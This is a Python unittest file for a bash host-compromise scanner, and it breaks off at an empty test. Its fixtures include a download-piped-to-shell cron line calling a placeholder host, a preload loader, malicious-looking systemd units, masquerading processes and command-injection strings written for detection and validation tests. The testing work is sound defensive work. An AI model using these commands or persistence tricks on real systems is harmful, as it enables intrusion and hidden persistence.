"""Offline fixtures: never inspect or alter the host's persistence configuration."""
import os
import gzip
from datetime import datetime, timedelta, timezone
from pathlib import Path
import shutil
import socket
import subprocess
import sys
import tempfile
import random
import unittest


SCRIPT = Path(__file__).resolve().parents[1] / "combotux.sh"
BASH = os.environ.get("COMBOTUX_TEST_BASH", shutil.which("bash"))


class ScannerTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.proc = self.root / "proc"
        self.proc.mkdir()
        self.now = 1800000000

    def file(self, path, text="", executable=False):
        target = self.root / path.lstrip("/")
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text)
        if executable:
            target.chmod(0o755)
        return target

    def run_scan(self, body, prelude=""):
        # Source exposes functions only; it does not run main or modify the host.
        setup = r'''
source "$COMBOTUX_SCRIPT"
ROOT=$(cd "$FIXTURE_ROOT" && pwd -P)
PROC=$ROOT/proc
NOW=1800000000
SELF=/combotux.sh
PKG=none
# Component fixtures exercise the complete pre-level check scope. Separate
# orchestration tests below assert that the actual CLI defaults to level 1.
SCAN_LEVEL=3
# SSH fixtures should not invoke their fake transport for capability discovery.
ssh_supports_update_host_keys() { return 0; }
# GNU stat shim allows the same deterministic fixtures on macOS and Linux.
stat() {
    local format= path=
    while [ "$#" -gt 0 ]; do
        case $1 in -L|--) shift ;; -c) format=$2; shift 2 ;; *) path=$1; shift ;; esac
    done
    case $format in
        %W) printf '%s\n' "${TEST_BIRTH:-0}" ;;
        %Y|%Z) printf '%s\n' "${TEST_CHANGED:-1799999900}" ;;
        %s) printf '100\n' ;;
        %a) command stat -c %a -- "$path" 2>/dev/null || command stat -f %Lp "$path" ;;
    esac
}
'''
        env = dict(os.environ, COMBOTUX_SCRIPT=str(SCRIPT), FIXTURE_ROOT=str(self.root), LC_ALL="C")
        result = subprocess.run([BASH, "-c", setup + prelude + "\n" + body],
                                env=env, text=True, capture_output=True)
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)
        self.assertEqual(result.stderr, "", result.stderr)
        return result.stdout

    def process(self, pid, comm, exe=None, args=None, flags=0, state="S", uid=1000, ppid=1):
        directory = self.proc / str(pid)
        directory.mkdir()
        (directory / "comm").write_text(comm + "\n")
        (directory / "status").write_text(f"State:\t{state} (state)\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\nPPid:\t{ppid}\n")
        (directory / "stat").write_text(f"{pid} ({comm}) {state} 1 1 1 0 0 {flags} 0\n")
        (directory / "cmdline").write_bytes(b"" if args is None else b"\0".join(x.encode() for x in args) + b"\0")
        (directory / "fd").mkdir()
        if exe is not None:
            (directory / "exe").symlink_to(exe)

    @staticmethod
    def socket_row(local_ip, local_port, peer_ip, peer_port, state, inode, retries=0, endian=sys.byteorder):
        def encoded(ip):
            family = socket.AF_INET6 if ":" in ip else socket.AF_INET
            data = socket.inet_pton(family, ip)
            return "".join(f"{int.from_bytes(data[i:i+4], endian):08X}" for i in range(0, len(data), 4))
        return (f" 0: {encoded(local_ip)}:{local_port:04X} {encoded(peer_ip)}:{peer_port:04X} {state} "
                f"00000000:00000000 01:00000010 {retries:08X} 1000 0 {inode} 1\n")

    def network_tables(self, **tables):
        for protocol in ("tcp", "udp", *[p for p in ("tcp6", "udp6") if p in tables]):
            self.file(f"proc/net/{protocol}", "sl local_address rem_address st queues timer retr uid timeout inode\n" +
                      "".join(tables.get(protocol, [])))

    def socket_owner(self, pid, inode, fd=3):
        (self.proc / str(pid) / "fd" / str(fd)).symlink_to(f"socket:[{inode}]")

    def auth_line(self, message, seconds_ago=60, program="sshd[123]", bsd=False):
        stamp = datetime.fromtimestamp(self.now - seconds_ago, timezone.utc)
        timestamp = stamp.strftime("%b %d %H:%M:%S") if bsd else stamp.strftime("%Y-%m-%dT%H:%M:%SZ")
        return f"{timestamp} host {program}: {message}\n"

    def lastlog_record(self, path, uid, timestamp=None, width=4, tty="pts/1", peer="192.0.2.1"):
        target = self.root / path
        if not target.exists():
            self.file(path)
        record = int(self.now - 60 if timestamp is None else timestamp).to_bytes(width, sys.byteorder)
        record += tty.encode().ljust(32, b"\0") + peer.encode().ljust(256, b"\0")
        with target.open("r+b") as stream:
            stream.seek(uid * (width + 288))
            stream.write(record)
        return target

    def minimal_auth_sources(self):
        self.file("etc/passwd", "root:x:0:0::/root:/bin/bash\nalice:x:10:10::/home/alice:/bin/bash\n")
        self.file("var/log/wtmp")
        self.file("var/log/btmp")
        self.file("var/log/lastlog")
        self.file("var/log/auth.log")

    @staticmethod
    def profile_prelude():
        return r'''
uname() { echo Linux; }
detect_os() { GAPS=0; }
scan_processes() { echo CALLED:processes; }
scan_network() { echo CALLED:network; }
scan_ssh_configs() { echo CALLED:ssh-configs; }
scan_login_auth() { echo CALLED:auth; }
scan_units() { echo CALLED:units; }
scan_persistence() { echo CALLED:persistence; }
scan_staging_files() { echo CALLED:staging; }
scan_binaries() { echo "CALLED:binaries:deep=$DEEP"; }
'''

    def test_kernel_disguise_requires_userspace_executable(self):
        self.process(100, "[kworker]", "/tmp/.cache/deadbeef01234567", ["[kworker]"])
        self.process(101, "kworker/0:1", flags=2097152)
        out = self.run_scan('scan_processes; printf "gaps=%s\\n" "$GAPS"')
        for rule in ("PROC_KERNEL_DISGUISE", "PROC_WRITABLE_PATH", "PROC_HIDDEN_PATH", "PROC_HASH_NAME"):
            self.assertIn(rule, out)
        self.assertIn("uid=1000", out)
        self.assertIn("gaps=0", out)
        self.assertNotIn("pid=101", out)

    def test_empty_cmdline_is_not_assumed_kernel_thread(self):
        self.process(100, "hidden")
        out = self.run_scan('scan_processes; printf "gaps=%s\\n" "$GAPS"')
        self.assertIn("gaps=1", out)

    def test_zombie_not_reported_as_visibility_gap(self):
        self.process(100, "zombie", state="Z")
        out = self.run_scan('scan_processes; printf "gaps=%s\\n" "$GAPS"')
        self.assertIn("gaps=0", out)

    def test_deleted_memfd_and_script_arguments(self):
        self.process(100, "worker", "/memfd:payload (deleted)", ["python3", "/dev/shm/job.py", "/combotux.sh", "secret-token"])
        out = self.run_scan("scan_processes")
        for rule in ("PROC_DELETED_EXE", "PROC_MEMFD", "PROC_TEMP_ARGUMENT"):
            self.assertIn(rule, out)
        self.assertNotIn("secret-token", out)
        self.assertNotIn("path argument=/combotux.sh", out)

    def test_recent_fallback_not_called_creation_time(self):
        out = self.run_scan('recent /file; printf "%s\\n" "$RECENCY"')
        self.assertIn("creation time unavailable", out)
        self.assertIn("mtime=", out)

    def test_birth_time_and_old_file(self):
        out = self.run_scan('TEST_BIRTH=1799999999; recent /file; printf "%s\\n" "$RECENCY"; '
                            'TEST_BIRTH=1700000000; if recent /file; then echo WRONG; fi')
        self.assertIn("birth=1799999999", out)
        self.assertNotIn("WRONG", out)

    def test_dpkg_owned_unowned_error_and_glob(self):
        prelude = r'''
PKG=dpkg
dpkg-query() {
    case $3 in
        /owned) echo 'base: /owned'; return 0 ;;
        /missing) echo 'dpkg-query: no path found matching pattern /missing'; return 1 ;;
        *) echo 'database unreadable'; return 2 ;;
    esac
}
'''
        out = self.run_scan('for p in /owned /missing /broken "/wild*"; do ownership "$p"; echo "$OWNER_STATUS"; done', prelude)
        self.assertEqual(out.splitlines(), ["owned", "unowned", "unknown", "unknown"])

    def test_rpm_error_is_not_unowned(self):
        out = self.run_scan('ownership /x; echo "$OWNER_STATUS"',
                            'PKG=rpm\nrpm() { echo "rpmdb damaged"; return 1; }')
        self.assertEqual(out.strip(), "unknown")

    def test_rpm_unowned(self):
        out = self.run_scan('ownership /x; echo "$OWNER_STATUS"',
                            'PKG=rpm\nrpm() { echo "file /x is not owned by any package"; return 1; }')
        self.assertEqual(out.strip(), "unowned")

    def test_merged_usr_ownership(self):
        self.file("/usr/bin/tool")
        (self.root / "bin").symlink_to(self.root / "usr/bin")
        prelude = r'''
PKG=dpkg
dpkg-query() {
    case $3 in /bin/tool) echo 'pkg: /bin/tool'; return 0 ;; esac
    echo 'dpkg-query: no path found matching pattern'; return 1
}
'''
        out = self.run_scan('ownership /usr/bin/tool; echo "$OWNER_STATUS"', prelude)
        self.assertEqual(out.strip(), "owned")

    def test_systemd_timer_dropin_and_mask(self):
        self.file("/etc/systemd/system/odd.timer", "[Timer]\nOnBootSec=1m\n")
        self.file("/etc/systemd/system/odd.service.d/override.conf", "[Service]\nExecStart=/dev/shm/worker\n")
        (self.root / "etc/systemd/system/masked.service").symlink_to("/dev/null")
        out = self.run_scan("scan_units", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertIn("UNIT_TIMER", out)
        self.assertIn("override.conf", out)
        self.assertIn("PERSIST_CONTENT", out)
        self.assertNotIn("UNIT_LINK_PATH", out)

    def test_user_unit_in_nonstandard_home(self):
        self.file("/etc/passwd", "alice:x:1000:1000::/srv/alice:/bin/bash\n")
        self.file("/srv/alice/.config/systemd/user/watch.timer", "[Timer]\nOnCalendar=daily\n")
        out = self.run_scan("scan_units")
        self.assertIn("/srv/alice/.config/systemd/user/watch.timer", out)

    def test_relative_unit_link_to_temporary_location(self):
        self.file("/tmp/evil.service", "[Service]\nExecStart=/bin/true\n")
        directory = self.root / "etc/systemd/system"
        directory.mkdir(parents=True)
        (directory / "odd.service").symlink_to("../../../tmp/evil.service")
        out = self.run_scan("scan_units")
        self.assertIn("UNIT_LINK_PATH", out)
        self.assertIn("resolved=/tmp/evil.service", out)

    def test_cron_loader_and_no_execution(self):
        self.file("/etc/cron.d/job", "* * * * * root curl https://example.invalid/x | sh\n# /tmp/comment\n")
        self.file("/etc/ld.so.preload", "/usr/local/lib/monitor.so\n")
        sentinel = self.root / "must-not-exist"
        self.file("/etc/profile.d/no-execute.sh", f"touch '{sentinel}'\n", executable=True)
        out = self.run_scan("scan_persistence")
        self.assertIn("download piped to shell", out)
        self.assertIn("LOADER_PRELOAD", out)
        self.assertNotIn("temporary-path reference", out)
        self.assertFalse(sentinel.exists())

    def test_unowned_binaries_and_local_context(self):
        self.file("/usr/bin/odd name", "binary", executable=True)
        self.file("/usr/bin/data", "not executable")
        self.file("/usr/local/bin/local", "local", executable=True)
        out = self.run_scan("scan_binaries", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertIn("BIN_UNOWNED:", out)
        self.assertIn("BIN_LOCAL_UNOWNED", out)
        self.assertIn("Executable files inspected: 2", out)
        self.assertNotIn("/usr/bin/data", out)

    def test_deep_finds_lib_executable(self):
        self.file("/usr/lib/hidden/tool", executable=True)
        out = self.run_scan("DEEP=1; scan_binaries", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertIn("/usr/lib/hidden/tool", out)

    def test_escape_sequences_and_newlines_are_sanitized(self):
        out = self.run_scan("finding HIGH TEST $'bad\\033[2J\\n[OK]\\rname'")
        self.assertNotIn("\x1b", out)
        self.assertEqual(len(out.splitlines()), 1)
        self.assertIn("bad?[2J?[OK]?name", out)

    def test_traversal_failure_counted(self):
        self.file("/usr/bin/file", executable=True)
        out = self.run_scan('scan_binaries; echo "gaps=$GAPS"', 'find() { return 1; }')
        self.assertIn("gaps=1", out)

    def test_os_release_is_data(self):
        sentinel = self.root / "must-not-exist"
        self.file("/etc/os-release", f'ID=debian\nVERSION_ID="13"\nPRETTY_NAME="$(touch {sentinel})"\n')
        out = self.run_scan("detect_os", 'dpkg-query() { return 0; }')
        self.assertIn(f"$(touch {sentinel})", out)
        self.assertIn("backend: dpkg", out)
        self.assertFalse(sentinel.exists())

    def test_scanning_keeps_fixture_content_and_metadata(self):
        self.file("/etc/cron.d/job", "* * * * * root /tmp/check\n")
        self.file("/usr/bin/tool", "payload", executable=True)
        self.file("/etc/ssh/ssh_config", "ProxyCommand /bin/false\n")
        self.file("/tmp/.staged", "#!/bin/sh\nexit 0\n", executable=True)
        self.file("/root/.ssh/.id_l", "sensitive key material\n")
        self.network_tables()
        def snapshot():
            return {str(p): (p.read_bytes(), p.stat().st_mode, p.stat().st_mtime_ns)
                    for p in self.root.rglob("*") if p.is_file()}
        before = snapshot()
        self.run_scan("scan_processes; scan_network; scan_ssh_configs; scan_persistence; scan_staging_files; scan_binaries")
        self.assertEqual(before, snapshot())

    def test_main_summary_exit_codes_and_forced_color(self):
        (self.proc / "1").mkdir()
        prelude = r'''
uname() { echo Linux; }
detect_os() { GAPS=0; }
scan_processes() { :; }
scan_network() { :; }
scan_ssh_configs() { :; }
scan_login_auth() { :; }
scan_units() { :; }
scan_persistence() { :; }
scan_staging_files() { :; }
scan_binaries() { :; }
'''
        out = self.run_scan('main --no-color; echo "status=$?"', prelude)
        self.assertIn("status=0", out)
        self.assertNotIn("\x1b", out)
        out = self.run_scan('scan_binaries() { finding HIGH TEST fixture; }; '
                            'main --color always; echo "status=$?"', prelude)
        self.assertIn("status=1", out)
        self.assertIn("\x1b[31m", out)
        out = self.run_scan('scan_binaries() { finding REVIEW TEST fixture; gap fixture; }; '
                            'main --no-color; echo "status=$?"', prelude)
        self.assertIn("status=2", out)

    def test_el6_release_fallback(self):
        self.file("/etc/redhat-release", "CentOS release 6.10 (Final)\n")
        out = self.run_scan("detect_os", 'rpm() { return 0; }')
        self.assertIn("CentOS release 6.10", out)
        self.assertIn("backend: rpm", out)

    def test_package_db_failure_disables_ownership(self):
        self.file("/etc/os-release", "ID=debian\nVERSION_ID=13\n")
        out = self.run_scan('detect_os; ownership /x; echo "$OWNER_STATUS"', 'dpkg-query() { return 2; }')
        self.assertIn("Package database unavailable", out)
        self.assertTrue(out.endswith("unknown\n"))

    def test_cli_help_version_and_usage_errors(self):
        for args, code in ((["--help"], 0), (["--version"], 0), (["--days", "0"], 64),
                           (["--days", "99999999999999999"], 64), (["--days", "01"], 64),
                           (["--days"], 64), (["--color", "bad"], 64), (["--bad"], 64),
                           (["-h"], 64), (["--host", ""], 64), (["--fleet"], 64),
                           (["--sudo"], 64), (["-h", "one", "-f", "hosts"], 64),
                           (["--auth-limit"], 64), (["--auth-limit", "0"], 64),
                           (["--auth-limit", "10001"], 64), (["--auth-limit", "01"], 64),
                           (["--level"], 64), (["--level", "0"], 64), (["--level", "4"], 64),
                           (["--level", "01"], 64), (["--level", "bogus"], 64)):
            result = subprocess.run([BASH, str(SCRIPT), *args], capture_output=True)
            self.assertEqual(result.returncode, code, (args, result.stderr))

    def test_single_host_streams_exact_script_and_options(self):
        out = self.run_scan('main -h root@server.example --days 14 --deep --no-color; echo "status=$?"', r'''
ssh() {
    printf 'arg=<%s>\n' "$@"
    cat > "$ROOT/payload"
    return 21
}
''')
        self.assertIn("arg=<root@server.example>", out)
        self.assertIn("arg=<bash -s -- --ssh-worker --days 14 --color never --level 3>", out)
        for option in ("BatchMode=yes", "StrictHostKeyChecking=yes", "ConnectTimeout=10", "-T", "-a", "-x",
                       "CheckHostIP=no", "ControlMaster=no", "ControlPath=none", "ClearAllForwardings=yes",
                       "PermitLocalCommand=no", "Tunnel=no", "UpdateHostKeys=no"):
            self.assertIn(f"arg=<{option}>", out)
        self.assertIn("server.example: findings present (scan exit=1)", out)
        self.assertIn("status=1", out)
        self.assertEqual((self.root / "payload").read_bytes(), SCRIPT.read_bytes())

    def test_fleet_parsing_continues_after_failures(self):
        self.file("hosts", "# comment\r\n\n  clean.example \r\nfindings.example\nincomplete.example\nfail.example\nlast.example")
        out = self.run_scan('main --fleet "$ROOT/hosts" --no-color; echo "status=$?"', r'''
ssh() {
    cat > /dev/null
    while [ "$1" != -- ]; do shift; done
    shift
    case $1 in
        clean.example|last.example) return 20 ;;
        findings.example) return 21 ;;
        incomplete.example) return 22 ;;
        fail.example) return 255 ;;
        *) echo "BAD POSITION: $*"; return 99 ;;
    esac
}
''')
        self.assertIn("Hosts: 5; without findings=2 findings=1 incomplete=1 failed=1", out)
        self.assertIn("last.example: completed without findings", out)
        self.assertIn("fail.example: SSH connection/authentication failure", out)
        self.assertIn("status=2", out)

    def test_fleet_validated_before_any_ssh(self):
        self.file("hosts", "valid.example\nbad;touch-something\n")
        out = self.run_scan('main -f "$ROOT/hosts" 2>/dev/null; echo "status=$?"',
                            'ssh() { echo MUST_NOT_CONNECT; }')
        self.assertIn("status=64", out)
        self.assertNotIn("MUST_NOT_CONNECT", out)

    def test_invalid_targets_are_rejected(self):
        out = self.run_scan(r'''
for host in '-oProxyCommand=bad' 'x;id' 'x$(id)' 'x/y' 'a@b@c' '@host' 'user@-host' 'a b' ''; do
    if valid_target "$host"; then echo "WRONGLY ACCEPTED: $host"; fi
done
for host in example.org root@example.org ssh-alias 192.0.2.1 ::1 root@2001:db8::1; do
    valid_target "$host" || echo "WRONGLY REJECTED: $host"
done
''')
        self.assertEqual(out, "")

    def test_empty_and_missing_fleet_file(self):
        self.file("hosts", "# only comments\n \n")
        out = self.run_scan('main -f "$ROOT/hosts" 2>/dev/null; echo "empty=$?"; '
                            'main -f "$ROOT/missing" 2>/dev/null; echo "missing=$?"',
                            'ssh() { echo MUST_NOT_CONNECT; }')
        self.assertIn("empty=64", out)
        self.assertIn("missing=64", out)
        self.assertNotIn("MUST_NOT_CONNECT", out)

    def test_remote_sudo_and_forced_color(self):
        out = self.run_scan('main --host admin@server --sudo --color always; echo "status=$?"', r'''
ssh() { printf 'arg=<%s>\n' "$@"; cat > /dev/null; return 20; }
''')
        self.assertIn("arg=<sudo -n bash -s -- --ssh-worker --days 7 --color always --level 3>", out)
        self.assertIn("status=0", out)

    def test_remote_command_failure_is_incomplete_overall(self):
        out = self.run_scan('main -h server --no-color; echo "status=$?"',
                            'ssh() { cat > /dev/null; return 127; }')
        self.assertIn("remote command or transport failure (transport exit=127)", out)
        self.assertIn("status=2", out)

    def test_remote_incomplete_scan_status(self):
        out = self.run_scan('main -h server --no-color; echo "status=$?"',
                            'ssh() { cat > /dev/null; return 22; }')
        self.assertIn("server: incomplete scan (scan exit=2)", out)
        self.assertIn("status=2", out)

    def test_streamed_script_entrypoint_runs(self):
        # Plain bash -s remains usable in addition to the SSH wrapper.
        result = subprocess.run([BASH, "-s", "--", "--version"], input=SCRIPT.read_bytes(), capture_output=True)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(b"Combotux 0.5.0", result.stdout)

    def test_mock_ssh_executes_streamed_payload(self):
        out = self.run_scan('main -h server --no-color; echo "status=$?"', r'''
ssh() {
    while [ "$1" != -- ]; do shift; done
    shift 2
    "$BASH" -c "$1 --version"
}
''')
        self.assertIn("Combotux 0.5.0", out)
        self.assertIn("status=0", out)

    def test_sudo_failure_not_misclassified_as_findings(self):
        out = self.run_scan('main -h admin@server --sudo --no-color; echo "status=$?"',
                            'ssh() { cat > /dev/null; return 1; }')
        self.assertIn("remote command or transport failure (transport exit=1)", out)
        self.assertNotIn("findings present", out)
        self.assertIn("status=2", out)

    def test_real_remote_wrapper_preserves_scanner_results(self):
        # Replace main only inside the mock's stdin stream, then execute the
        # real remote shell command. No Linux scan or SSH connection is made.
        for code in (0, 1, 2):
            prelude = r'''
ssh() {
    while [ "$1" != -- ]; do shift; done
    shift 2
    awk -v status="$TEST_SCAN_STATUS" '/^# Execute entry point/ {print "main() { return " status "; }"} {print}' | "$BASH" -c "$1"
}
'''
            out = self.run_scan(f'TEST_SCAN_STATUS={code}; main -h server --no-color; echo "status=$?"', prelude)
            self.assertIn(f"scan exit={code}", out)
            self.assertIn(f"status={code}", out)

    def test_public_connections_prioritize_ssh_and_interpreters(self):
        self.process(100, "ssh", "/usr/bin/ssh", ["ssh", "server"])
        self.process(101, "python3", "/usr/bin/python3", ["python3", "job.py"])
        self.socket_owner(100, 10)
        self.socket_owner(101, 11)
        self.network_tables(tcp=[self.socket_row("10.0.0.1", 40001, "154.26.214.82", 443, "01", 10),
                                 self.socket_row("10.0.0.1", 40002, "186.244.249.128", 443, "01", 11)])
        out = self.run_scan("scan_network", 'ownership() { OWNER_STATUS=owned; }')
        self.assertEqual(out.count("[HIGH] NET_PUBLIC_PEER"), 2)
        self.assertIn("peer=154.26.214.82:443", out)
        self.assertIn("peer=186.244.249.128:443", out)
        self.assertIn("direction unconfirmed", out)
        self.assertIn("Socket records inspected: 2", out)

    def test_owned_normal_public_peer_is_review(self):
        self.process(100, "webserver", "/usr/bin/webserver", ["webserver"])
        self.socket_owner(100, 10)
        self.network_tables(tcp=[self.socket_row("10.0.0.1", 443, "8.8.8.8", 51000, "01", 10)])
        out = self.run_scan("scan_network", 'ownership() { OWNER_STATUS=owned; }')
        self.assertIn("[REVIEW] NET_PUBLIC_PEER", out)
        self.assertNotIn("[HIGH]", out)
        self.assertIn("direction unconfirmed", out)

    def test_syn_sent_retries_and_beacon_ports(self):
        self.process(100, "worker", "/opt/worker", ["worker"])
        for i in range(3):
            self.socket_owner(100, i + 10, i + 3)
        self.network_tables(tcp=[self.socket_row("10.0.0.1", 40000 + i, "139.180.139.228", port, "02", i + 10, retries=i)
                                 for i, port in enumerate((5353, 8080, 8081))])
        out = self.run_scan("scan_network", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertEqual(out.count("NET_SYN_SENT:"), 3)
        self.assertIn("retransmits=2", out)
        self.assertIn("firewall blocking is not established", out)

    def test_suspicious_wildcard_and_loopback_listeners(self):
        self.process(100, "redis-server", "/opt/.redis/server", ["redis-server"])
        for i in range(3):
            self.socket_owner(100, i + 10, i + 3)
        self.network_tables(tcp=[self.socket_row(ip, port, "0.0.0.0", 0, "0A", i + 10)
                                 for i, (ip, port) in enumerate((("127.0.0.1", 1080), ("0.0.0.0", 9444), ("127.0.0.1", 22001)))])
        out = self.run_scan("scan_network", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertEqual(out.count("NET_SUSPICIOUS_LISTENER:"), 3)
        self.assertIn("local=127.0.0.1:1080", out)
        self.assertIn("local=0.0.0.0:9444", out)

    def test_normal_package_owned_listener_not_flagged(self):
        self.file("etc/passwd", "redis:x:1000:1000::/var/lib/redis:/bin/false\n")
        self.process(100, "redis-server", "/usr/bin/redis-server", ["redis-server *:6379"])
        self.socket_owner(100, 10)
        self.network_tables(tcp=[self.socket_row("0.0.0.0", 6379, "0.0.0.0", 0, "0A", 10)])
        out = self.run_scan("scan_network", 'ownership() { OWNER_STATUS=owned; }')
        self.assertNotIn("NET_SUSPICIOUS_LISTENER", out)
        self.assertNotIn("[GAP]", out)

    def test_forked_package_owned_redis_listener_is_reviewed(self):
        self.file("etc/passwd", "redis:x:1000:1000::/var/lib/redis:/bin/false\n")
        self.process(100, "redis-server", "/usr/bin/redis-server", ["redis-server"], ppid=50)
        self.socket_owner(100, 10)
        self.network_tables(tcp=[self.socket_row("0.0.0.0", 9444, "0.0.0.0", 0, "0A", 10)])
        out = self.run_scan("scan_processes; scan_network", 'ownership() { OWNER_STATUS=owned; }')
        self.assertIn("expected_ppid=1", out)
        self.assertIn("NET_SUSPICIOUS_LISTENER", out)

    def test_udp_public_peer_and_bound_socket(self):
        self.process(100, "worker", "/opt/worker", ["worker"])
        self.socket_owner(100, 10)
        self.socket_owner(100, 11, 4)
        self.network_tables(udp=[self.socket_row("10.0.0.1", 45000, "8.8.8.8", 53, "01", 10),
                                 self.socket_row("0.0.0.0", 5353, "0.0.0.0", 0, "07", 11)])
        out = self.run_scan("scan_network", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertIn("NET_UDP_PUBLIC", out)
        self.assertIn("UDP bound socket", out)

    def test_ipv6_and_mapped_ipv4_public_peers(self):
        self.process(100, "ssh", "/usr/bin/ssh", ["ssh"])
        self.socket_owner(100, 10)
        self.socket_owner(100, 11, 4)
        self.network_tables(tcp6=[self.socket_row("::1", 40000, "2606:4700::1111", 443, "01", 10),
                                  self.socket_row("::ffff:10.0.0.1", 40001, "::ffff:154.26.214.82", 443, "01", 11)])
        out = self.run_scan("scan_network", 'ownership() { OWNER_STATUS=owned; }')
        self.assertEqual(out.count("NET_PUBLIC_PEER:"), 2)
        self.assertIn("[2606:4700:0000:0000:0000:0000:0000:1111]:443", out)

    def test_private_special_and_documentation_peers_not_public(self):
        peers = ["10.1.2.3", "127.0.0.1", "192.168.1.1", "172.16.0.1", "100.64.1.1", "169.254.1.1",
                 "192.0.2.1", "198.51.100.1", "203.0.113.1", "224.0.0.1", "255.255.255.255", "198.18.0.1"]
        self.network_tables(tcp=[self.socket_row("10.0.0.1", 40000, ip, 443, "01", i + 10) for i, ip in enumerate(peers)],
                            tcp6=[self.socket_row("::1", 40000, ip, 443, "01", i + 100)
                                  for i, ip in enumerate(("::1", "fe80::1", "fd00::1", "2001:db8::1", "::ffff:192.168.1.1"))])
        out = self.run_scan("scan_network")
        self.assertNotIn("NET_PUBLIC_PEER", out)
        self.assertNotIn("[GAP]", out)

    def test_byte_order_decoding_on_both_architectures(self):
        for endian in ("little", "big"):
            self.network_tables(tcp=[self.socket_row("10.1.2.3", 12345, "154.26.214.82", 443, "01", 10, endian=endian)],
                                tcp6=[self.socket_row("::1", 12345, "2606:4700::1111", 443, "01", 11, endian=endian)])
            out = self.run_scan(f'socket_table "$PROC/net/tcp" tcp {int(endian == "little")}; '
                                f'socket_table "$PROC/net/tcp6" tcp6 {int(endian == "little")}')
            self.assertIn("10.1.2.3:12345|154.26.214.82:443", out)
            self.assertIn("[2606:4700:0000:0000:0000:0000:0000:1111]:443", out)

    def test_shared_socket_maps_all_owners_but_deduplicates_fds(self):
        for pid in (100, 101):
            self.process(pid, "worker", "/opt/worker", ["worker"])
            self.socket_owner(pid, 10)
        self.socket_owner(100, 10, 4)
        self.network_tables(tcp=[self.socket_row("10.0.0.1", 40000, "8.8.8.8", 443, "01", 10)])
        out = self.run_scan("scan_network", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertEqual(out.count("NET_PUBLIC_PEER:"), 2)
        self.assertIn("pid=100", out)
        self.assertIn("pid=101", out)

    def test_unmapped_socket_is_reported_with_coverage_gap(self):
        self.network_tables(tcp=[self.socket_row("10.0.0.1", 40000, "8.8.8.8", 443, "01", 10)])
        out = self.run_scan("scan_network")
        self.assertIn("NET_PUBLIC_PEER", out)
        self.assertIn("pid=?", out)
        self.assertIn("could not be mapped to a PID", out)

    def test_malformed_socket_and_missing_tables_are_gaps(self):
        self.network_tables(tcp=["invalid row\n"])
        out = self.run_scan("scan_network")
        self.assertIn("malformed socket-table records", out)
        (self.proc / "net/tcp").unlink()
        out = self.run_scan("scan_network")
        self.assertIn("Cannot read socket table", out)

    def test_inaccessible_fd_directory_is_a_coverage_gap(self):
        self.process(100, "worker", "/opt/worker", ["worker"])
        (self.proc / "100/fd").rmdir()
        self.network_tables()
        out = self.run_scan("scan_network")
        self.assertIn("Cannot enumerate fd directories for 1 live processes", out)

    def test_network_package_query_errors_do_not_mark_executable_unowned(self):
        self.process(100, "worker", "/opt/worker", ["worker"])
        self.socket_owner(100, 10)
        self.network_tables(tcp=[self.socket_row("0.0.0.0", 1080, "0.0.0.0", 0, "0A", 10)])
        out = self.run_scan("scan_network", 'PKG=rpm; ownership() { OWNER_STATUS=unknown; }')
        self.assertIn("NET_LISTENER_UNATTRIBUTED", out)
        self.assertNotIn("NET_SUSPICIOUS_LISTENER", out)
        self.assertIn("Package ownership unknown for 1 network process executables", out)

    def test_daemon_masquerades_and_wrong_user_parent(self):
        self.file("etc/passwd", "root:x:0:0::/root:/bin/bash\ntunnelrelay:x:1000:1000::/srv/tunnel:/bin/bash\n")
        self.process(100, "dbus-daemon", "/usr/bin/ssh", ["dbus-daemon"])
        self.process(101, "systemd-logind", "/usr/lib/systemd/systemd-logind", ["systemd-logind"], ppid=50)
        self.process(102, "auditd", "/root/.ssh/.sd", ["/root/.ssh/.sd"], uid=0)
        out = self.run_scan("scan_processes")
        self.assertIn("PROC_NAME_MISMATCH", out)
        self.assertIn("daemon=dbus-daemon", out)
        self.assertIn("daemon=systemd-logind uid=1000 user=tunnelrelay ppid=50", out)
        self.assertIn("expected_uid=0", out)
        self.assertIn("expected_ppid=1", out)
        self.assertIn("daemon=auditd", out)

    def test_legitimate_daemon_identity_and_truncation(self):
        self.process(100, "systemd-logind", "/usr/lib/systemd/systemd-logind", ["/usr/lib/systemd/systemd-logind"], uid=0)
        self.process(101, "very-long-proce", "/usr/bin/very-long-process-name", ["very-long-process-name"])
        out = self.run_scan("scan_processes")
        self.assertNotIn("PROC_DAEMON_IDENTITY", out)
        self.assertNotIn("PROC_NAME_MISMATCH", out)

    def test_shell_symlink_alias_is_not_masquerade(self):
        binary = self.file("usr/bin/dash", "binary", executable=True)
        (binary.parent / "sh").symlink_to(binary)
        self.process(100, "sh", str(binary), ["sh", "job.sh"])
        out = self.run_scan("scan_processes")
        self.assertNotIn("PROC_NAME_MISMATCH", out)

    def test_ssh_flags_redact_values_and_handle_clusters(self):
        self.process(100, "dbus-daemon", "/usr/bin/ssh", ["dbus-daemon", "-vND127.0.0.1:1080", "-R", "22001:host:22",
                                                            "-L8080:host:80", "-w", "any:any", "-F", "/root/.ssh/.cfg",
                                                            "-o", "ProxyCommand=secret-command", "user@server"])
        out = self.run_scan("scan_processes")
        self.assertIn("SSH_PROCESS_FLAGS", out)
        for flag in ("-N", "-D", "-R", "-L", "-w", "-F(non-default)", "-oproxycommand"):
            self.assertIn(flag, out)
        for secret in ("127.0.0.1:1080", "22001:host:22", "8080:host:80", "any:any", "secret-command", "user@server"):
            self.assertNotIn(secret, out)

    def test_ssh_normal_flags_and_remote_command_not_tunnel_flags(self):
        self.process(100, "ssh", "/usr/bin/ssh", ["ssh", "-i", "/root/.ssh/id_ed25519", "-p22", "server", "command", "-R", "remote-data"])
        self.process(101, "ssh", "/usr/bin/ssh", ["ssh", "-F", "/etc/ssh/ssh_config", "server"])
        out = self.run_scan("scan_processes")
        self.assertNotIn("SSH_PROCESS_FLAGS", out)

    def test_ssh_options_after_destination_and_spaced_proxycommand(self):
